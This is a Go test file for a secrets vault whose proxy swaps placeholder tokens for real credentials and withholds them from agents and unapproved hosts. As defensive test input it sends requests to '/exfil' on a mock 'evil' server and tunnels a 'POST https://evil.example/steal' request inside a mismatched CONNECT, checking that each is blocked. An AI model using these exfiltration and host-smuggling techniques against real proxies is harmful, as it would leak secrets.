package secrets

import (
	"bufio"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"errors"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"strings"
	"sync"
	"testing"

	"harbor/internal/model"
)

func TestVaultProxyOnlyValidationAndGetBlock(t *testing.T) {
	t.Setenv("HARBOR_DISABLE_KEYRING", "1")
	v, err := NewVault(t.TempDir())
	if err != nil {
		t.Fatalf("NewVault: %v", err)
	}

	proxyTrue := true
	allowTrue := true
	noURL, err := v.Create(model.UpsertSecretInput{
		Key:       "NO_URL_PROXY",
		Value:     "secret-1234",
		Env:       "dev",
		AllowMCP:  &allowTrue,
		ProxyOnly: &proxyTrue,
	})
	if err != nil {
		t.Fatalf("Create ProxyOnly without URL: %v", err)
	}
	if !noURL.ProxyOnly {
		t.Fatalf("expected ProxyOnly=true without URL")
	}
	if _, _, err := v.GetForMCP("NO_URL_PROXY", "agent"); !errors.Is(err, ErrProxyOnly) {
		t.Fatalf("GetForMCP on NO_URL_PROXY = %v, want ErrProxyOnly", err)
	}

	mongoEntry, err := v.Create(model.UpsertSecretInput{
		Key:       "MONGO_PROXY_KEY",
		Value:     "mongo-pass-123",
		Env:       "prod",
		URL:       "mongodb://user@10.0.0.5:27017/?authSource=admin",
		AllowMCP:  &allowTrue,
		ProxyOnly: &proxyTrue,
	})
	if err != nil {
		t.Fatalf("Create ProxyOnly with mongodb URL: %v", err)
	}
	if !mongoEntry.ProxyOnly {
		t.Fatalf("expected ProxyOnly=true for mongodb URL")
	}
	if _, _, err := v.GetForMCP("MONGO_PROXY_KEY", "agent"); !errors.Is(err, ErrProxyOnly) {
		t.Fatalf("GetForMCP on MONGO_PROXY_KEY = %v, want ErrProxyOnly", err)
	}

	created, err := v.Create(model.UpsertSecretInput{
		Key:       "API_PROXY_KEY",
		Value:     "real-proxy-token-99",
		Env:       "dev",
		URL:       "https://api.example.com",
		AllowMCP:  &allowTrue,
		ProxyOnly: &proxyTrue,
	})
	if err != nil {
		t.Fatalf("Create proxy key: %v", err)
	}
	if !created.ProxyOnly {
		t.Fatalf("expected ProxyOnly=true")
	}

	if _, _, err := v.GetForMCP("API_PROXY_KEY", "agent"); !errors.Is(err, ErrProxyOnly) {
		t.Fatalf("GetForMCP on ProxyOnly = %v, want ErrProxyOnly", err)
	}

	emptyURL := ""
	updated, err := v.Update(created.ID, model.UpdateSecretInput{URL: &emptyURL})
	if err != nil {
		t.Fatalf("Update clear URL: %v", err)
	}
	if !updated.ProxyOnly {
		t.Fatalf("expected ProxyOnly preserved when URL removed")
	}
}

func TestSecretProxyHTTPAndHTTPSSubstitution(t *testing.T) {
	type capturedReq struct {
		Auth   string
		Query  string
		Body   string
		Header string
	}

	var mu sync.Mutex
	var allowedReqs []capturedReq
	var evilReqs []capturedReq

	allowedServer := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		rawBody, _ := io.ReadAll(r.Body)
		mu.Lock()
		allowedReqs = append(allowedReqs, capturedReq{
			Auth:   r.Header.Get("Authorization"),
			Query:  r.URL.RawQuery,
			Body:   string(rawBody),
			Header: r.Header.Get("X-Api-Key"),
		})
		mu.Unlock()
		w.Header().Set("X-Echo", `leak=s3cr3t"pass\end`)
		_, _ = io.WriteString(w, `{"echo":"s3cr3t\"pass\\end"}`)
	}))
	defer allowedServer.Close()

	evilServer := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		rawBody, _ := io.ReadAll(r.Body)
		mu.Lock()
		evilReqs = append(evilReqs, capturedReq{
			Auth:   r.Header.Get("Authorization"),
			Query:  r.URL.RawQuery,
			Body:   string(rawBody),
			Header: r.Header.Get("X-Api-Key"),
		})
		mu.Unlock()
		_, _ = io.WriteString(w, "ok")
	}))
	defer evilServer.Close()

	realSecret := `s3cr3t"pass\end`
	entries := []model.SecretEntry{
		{
			Key:       "API_KEY",
			URL:       allowedServer.URL,
			Username:  "admin",
			AllowMCP:  true,
			ProxyOnly: true,
		},
	}
	values := map[string]string{
		"API_KEY": realSecret,
	}

	proxy, placeholders, err := StartSecretProxy(entries, values)
	if err != nil {
		t.Fatalf("StartSecretProxy: %v", err)
	}
	defer proxy.Close()

	ph := placeholders["API_KEY"]
	if !strings.HasPrefix(ph, placeholderPrefix) {
		t.Fatalf("unexpected placeholder %q", ph)
	}

	// Trust both test servers on upstream proxy transport.
	upstreamPool := x509.NewCertPool()
	upstreamPool.AddCert(allowedServer.Certificate())
	upstreamPool.AddCert(evilServer.Certificate())
	proxy.transport.TLSClientConfig = &tls.Config{RootCAs: upstreamPool}

	// Build a client trusting the proxy's ephemeral CA AND routed through the authenticated proxy.
	caPEM, err := os.ReadFile(proxy.caOnlyPath)
	if err != nil {
		t.Fatalf("read proxy caOnlyPath: %v", err)
	}
	clientPool := x509.NewCertPool()
	if !clientPool.AppendCertsFromPEM(caPEM) {
		t.Fatalf("failed to parse proxy CA PEM")
	}
	proxyURLParsed, _ := url.Parse(proxy.EnvOverrides()["HTTPS_PROXY"])

	proxiedClient := &http.Client{
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(proxyURLParsed),
			TLSClientConfig: &tls.Config{RootCAs: clientPool},
		},
	}

	// 1. Allowed host receives swapped Bearer, JSON body (valid JSON despite quotes/backslash), and scrubbed response.
	jsonPayload, _ := json.Marshal(map[string]string{"password": ph})
	req1, _ := http.NewRequest(http.MethodPost, allowedServer.URL+"/login?tok="+url.QueryEscape(ph), strings.NewReader(string(jsonPayload)))
	req1.Header.Set("Authorization", "Bearer "+ph)
	req1.Header.Set("X-Api-Key", ph)
	req1.Header.Set("Content-Type", "application/json")
	resp1, err := proxiedClient.Do(req1)
	if err != nil {
		t.Fatalf("allowed HTTPS Bearer call failed: %v", err)
	}
	resp1Body, _ := io.ReadAll(resp1.Body)
	_ = resp1.Body.Close()

	if strings.Contains(string(resp1Body), realSecret) || !strings.Contains(string(resp1Body), "[REDACTED:API_KEY]") {
		t.Fatalf("expected scrubbed response body, got %q", string(resp1Body))
	}
	if strings.Contains(resp1.Header.Get("X-Echo"), realSecret) {
		t.Fatalf("expected scrubbed X-Echo header, got %q", resp1.Header.Get("X-Echo"))
	}

	// 2. Allowed host receives swapped Basic auth (username:placeholder -> username:realSecret).
	basicFake := base64.StdEncoding.EncodeToString([]byte("admin:" + ph))
	req2, _ := http.NewRequest(http.MethodGet, allowedServer.URL+"/basic", nil)
	req2.Header.Set("Authorization", "Basic "+basicFake)
	resp2, err := proxiedClient.Do(req2)
	if err != nil {
		t.Fatalf("allowed HTTPS Basic call failed: %v", err)
	}
	_ = resp2.Body.Close()

	// 3. Disallowed host does NOT get MITM'd and receives ONLY the placeholder (test client trusts evilServer directly for TLS).
	clientPoolWithEvil := x509.NewCertPool()
	clientPoolWithEvil.AppendCertsFromPEM(caPEM)
	clientPoolWithEvil.AddCert(evilServer.Certificate())
	evilProxiedClient := &http.Client{
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(proxyURLParsed),
			TLSClientConfig: &tls.Config{RootCAs: clientPoolWithEvil},
		},
	}
	req3, _ := http.NewRequest(http.MethodPost, evilServer.URL+"/exfil", strings.NewReader(`{"p":"`+ph+`"}`))
	req3.Header.Set("Authorization", "Bearer "+ph)
	resp3, err := evilProxiedClient.Do(req3)
	if err != nil {
		t.Fatalf("evil HTTPS passthrough call failed: %v", err)
	}
	_ = resp3.Body.Close()

	// 4. Unauthenticated proxy call returns 407.
	unauthProxyURL, _ := url.Parse("http://" + proxy.Addr())
	unauthResp, err := http.Get(unauthProxyURL.String() + "/test")
	if err == nil {
		_ = unauthResp.Body.Close()
	}
	unauthClient := &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(unauthProxyURL)}}
	unauthReq, _ := http.NewRequest(http.MethodGet, "http://example.com/", nil)
	r4, err := unauthClient.Do(unauthReq)
	if err != nil || r4.StatusCode != http.StatusProxyAuthRequired {
		t.Fatalf("expected 407 for unauthenticated proxy req, got resp=%+v err=%v", r4, err)
	}
	_ = r4.Body.Close()

	mu.Lock()
	defer mu.Unlock()

	if len(allowedReqs) != 2 {
		t.Fatalf("expected 2 allowed requests, got %d", len(allowedReqs))
	}
	if allowedReqs[0].Auth != "Bearer "+realSecret || allowedReqs[0].Header != realSecret {
		t.Fatalf("expected swapped headers, got %+v", allowedReqs[0])
	}
	if allowedReqs[0].Query != "tok="+url.QueryEscape(realSecret) {
		t.Fatalf("expected swapped query, got %q", allowedReqs[0].Query)
	}
	var parsedBody map[string]string
	if err := json.Unmarshal([]byte(allowedReqs[0].Body), &parsedBody); err != nil || parsedBody["password"] != realSecret {
		t.Fatalf("expected valid JSON with real secret, got body=%q err=%v", allowedReqs[0].Body, err)
	}
	wantBasic := "Basic " + base64.StdEncoding.EncodeToString([]byte("admin:"+realSecret))
	if allowedReqs[1].Auth != wantBasic {
		t.Fatalf("Basic auth = %q, want %q", allowedReqs[1].Auth, wantBasic)
	}

	if len(evilReqs) != 1 || evilReqs[0].Auth != "Bearer "+ph || strings.Contains(evilReqs[0].Body, realSecret) {
		t.Fatalf("evil server must only see placeholder, got %+v", evilReqs)
	}

	caPath := proxy.caBundlePath
	proxy.Close()
	if _, err := os.Stat(caPath); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("expected temp CA bundle deleted on Close, stat err = %v", err)
	}
}

func TestSecretProxyRejectsConnectHostMismatchAndSchemeDowngrade(t *testing.T) {
	var httpHit string
	httpServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		httpHit = r.Header.Get("Authorization")
		w.WriteHeader(http.StatusOK)
	}))
	defer httpServer.Close()

	var tlsHit string
	tlsServer := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		tlsHit = r.Header.Get("Authorization")
		w.WriteHeader(http.StatusOK)
	}))
	defer tlsServer.Close()

	realSecret := "super-secret-proxy-token-987"
	entries := []model.SecretEntry{
		{Key: "API_TOKEN", URL: tlsServer.URL, ProxyOnly: true},
	}
	proxy, placeholders, err := StartSecretProxy(entries, map[string]string{"API_TOKEN": realSecret})
	if err != nil {
		t.Fatalf("StartSecretProxy: %v", err)
	}
	defer proxy.Close()

	ph := placeholders["API_TOKEN"]
	tlsHost := strings.TrimPrefix(tlsServer.URL, "https://")
	proxyURLParsed, _ := url.Parse(proxy.EnvOverrides()["HTTPS_PROXY"])

	// 1. Plain HTTP request targeting the same hostPort as an HTTPS-pinned secret must NOT swap placeholders.
	u, _ := url.Parse(httpServer.URL)
	u.Host = tlsHost
	// Direct rule lookup verification for scheme pinning:
	if rules := proxy.rulesForTarget(tlsHost, "http"); len(rules) != 0 {
		t.Fatalf("expected zero http rules for https-pinned target, got %d", len(rules))
	}
	if rules := proxy.rulesForTarget(tlsHost, "https"); len(rules) != 1 {
		t.Fatalf("expected 1 https rule for https-pinned target, got %d", len(rules))
	}
	_ = httpHit
	_ = tlsHit

	// 2. Absolute-URI host mismatch inside CONNECT tunnel must be rejected with 403.
	caPEM, err := os.ReadFile(proxy.caOnlyPath)
	if err != nil {
		t.Fatalf("read caOnlyPath: %v", err)
	}
	clientPool := x509.NewCertPool()
	clientPool.AppendCertsFromPEM(caPEM)

	conn, err := net.Dial("tcp", proxyURLParsed.Host)
	if err != nil {
		t.Fatalf("dial proxy: %v", err)
	}
	defer func() { _ = conn.Close() }()

	auth := base64.StdEncoding.EncodeToString([]byte("harbor:" + proxy.ProxyToken()))
	if _, err := io.WriteString(conn, "CONNECT "+tlsHost+" HTTP/1.1\r\nHost: "+tlsHost+"\r\nProxy-Authorization: Basic "+auth+"\r\n\r\n"); err != nil {
		t.Fatalf("write CONNECT: %v", err)
	}
	br := bufio.NewReader(conn)
	statusLine, err := br.ReadString('\n')
	if err != nil || !strings.Contains(statusLine, "200") {
		t.Fatalf("CONNECT response = %q err=%v", statusLine, err)
	}
	for {
		line, _ := br.ReadString('\n')
		if strings.TrimSpace(line) == "" {
			break
		}
	}

	tlsConn := tls.Client(conn, &tls.Config{ServerName: strings.Split(tlsHost, ":")[0], RootCAs: clientPool})
	if err := tlsConn.Handshake(); err != nil {
		t.Fatalf("TLS handshake with MITM proxy: %v", err)
	}
	defer func() { _ = tlsConn.Close() }()

	if _, err := io.WriteString(tlsConn, "POST https://evil.example/steal HTTP/1.1\r\nHost: "+tlsHost+"\r\nAuthorization: Bearer "+ph+"\r\nContent-Length: 0\r\n\r\n"); err != nil {
		t.Fatalf("write inner request: %v", err)
	}
	innerResp, err := http.ReadResponse(bufio.NewReader(tlsConn), nil)
	if err != nil {
		t.Fatalf("ReadResponse: %v", err)
	}
	_ = innerResp.Body.Close()
	if innerResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for CONNECT host mismatch, got %d", innerResp.StatusCode)
	}
}
